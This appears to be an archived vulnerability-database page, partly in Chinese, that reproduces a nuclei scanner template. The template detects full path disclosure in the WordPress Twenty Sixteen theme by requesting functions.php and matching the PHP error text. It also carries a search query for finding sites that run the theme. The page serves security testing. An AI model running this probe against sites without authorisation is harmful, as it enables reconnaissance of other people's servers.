---
title: 'wp-twentysixteen-fpd: WordPress Twenty Sixteen - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Twenty Sixteen
published: '2025-12-02'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-twentysixteen-fpd.yaml
biupoc_url: https://poc.biu.life/ti/qJRghxwHimET3Hm7ta5ZcslPX96ICJ-mBEfZnp-ixPvUJFRrgvPflawPT2QUlyVQuyiHf90SgbAKobOLeD-dbOrCVxa9fCcJPWRQoGYGnb0zl_ljiA
references:
- https://github.com/projectdiscovery/nuclei-templates/releases
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.3
- https://cve.imfht.com/poc_detail/ec968a908b2d470c0a6d0774fbc6d52c57efb0b1
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-twentysixteen-fpd.yaml
---

# wp-twentysixteen-fpd: WordPress Twenty Sixteen - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qJRghxwHimET3Hm7ta5ZcslPX96ICJ-mBEfZnp-ixPvUJFRrgvPflawPT2QUlyVQuyiHf90SgbAKobOLeD-dbOrCVxa9fCcJPWRQoGYGnb0zl_ljiA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Twenty Sixteen
- **收录日期**：2025-12-02
- **PoC 状态**：Public

## 描述

WordPress Twenty Sixteen theme files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wp-twentysixteen-fpd

info:
  name: WordPress Twenty Sixteen - Full Path Disclosure
  author: theamanrawat
  severity: low
  description: |
    WordPress Twenty Sixteen theme files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/themes/twentysixteen/
  metadata:
    verified: true
    max-request: 1
    publicwww-query: "/wp-content/themes/twentysixteen/"
  tags: debug,wordpress,fpd,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/themes/twentysixteen/functions.php"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "/themes/twentysixteen/")'
          - 'contains(body, "Call to undefined function")'
        condition: and
# digest: 480a0045304302200a05c0733772c5b5c83954ab13456c800559e0d615f3801e713656ed504f3185021f591e13a48c2cd93f3d301a7fe779aa7b52eee086e8321fa74c22987f59aaa5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-twentysixteen-fpd-wordpress-twenty-sixteen-full-path-disclosure.yaml`](../../pocs/2025/2025_wp-twentysixteen-fpd-wordpress-twenty-sixteen-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-twentysixteen-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/releases
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.3
- https://cve.imfht.com/poc_detail/ec968a908b2d470c0a6d0774fbc6d52c57efb0b1
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-twentysixteen-fpd.yaml
